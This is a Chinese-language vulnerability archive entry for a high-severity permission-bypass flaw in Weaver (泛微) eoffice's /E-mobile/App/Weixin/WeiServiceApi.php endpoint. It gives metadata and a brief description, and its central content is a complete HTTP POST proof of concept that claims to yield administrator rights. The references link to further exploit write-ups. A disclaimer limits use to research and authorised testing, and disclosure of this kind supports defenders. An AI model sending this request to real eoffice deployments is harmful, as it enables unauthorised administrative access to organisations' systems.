---
title: 泛微 eoffice /E-mobile/App/Weixin/WeiServiceApi.php 权限绕过漏洞
cve: ''
severity: 高危
type: 权限绕过
vendor: 泛微
product: 泛微eoffice
published: '2025-11-14'
poc: Public
language: http
source: https://gobysec.net/updates#Weaver
biupoc_url: https://poc.biu.life/ti/upAcuUuybnaHGf_Io3x50oJheGsjsVeqP8U9dSY4s19gaqC_zSC-yNsYFEgv34V2gvK6VB5I2qMrkU2KMsK5hY9PJEiyy3z7f7uKHbev0cZV9QqBl6JhNJTwFhnj_UI
references:
- https://blog.csdn.net/qq_18193739/article/details/134020652
- https://www.secevery.com/toBugInfo?id=1868557905852940290
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE-eoffice-webservice-file-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677388.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-OfficeServer.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# 泛微 eoffice /E-mobile/App/Weixin/WeiServiceApi.php 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/upAcuUuybnaHGf_Io3x50oJheGsjsVeqP8U9dSY4s19gaqC_zSC-yNsYFEgv34V2gvK6VB5I2qMrkU2KMsK5hY9PJEiyy3z7f7uKHbev0cZV9QqBl6JhNJTwFhnj_UI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：权限绕过
- **影响产品**：泛微eoffice
- **收录日期**：2025-11-14
- **PoC 状态**：Public

## 描述

泛微 eoffice 是一款广泛应用于企业的办公自动化系统。该漏洞存在于 /E-mobile/App/Weixin/WeiServiceApi.php 接口中，攻击者可以通过发送特制的请求绕过权限验证，进而获取到管理员的权限。

## PoC

```http
POST /E-mobile/App/Weixin/WeiServiceApi.php?a=other HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 19
User-Agent: Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv 11.0) like Gecko
Accept-Encoding: gzip

user=admin&status=1
```

独立文件：[`pocs/2025/2025_泛微-eoffice-e-mobile-app-weixin-weiserviceapi-php-权限绕过漏洞.http`](../../pocs/2025/2025_泛微-eoffice-e-mobile-app-weixin-weiserviceapi-php-权限绕过漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Weaver
- https://blog.csdn.net/qq_18193739/article/details/134020652
- https://www.secevery.com/toBugInfo?id=1868557905852940290
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE-eoffice-webservice-file-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677388.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-OfficeServer.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
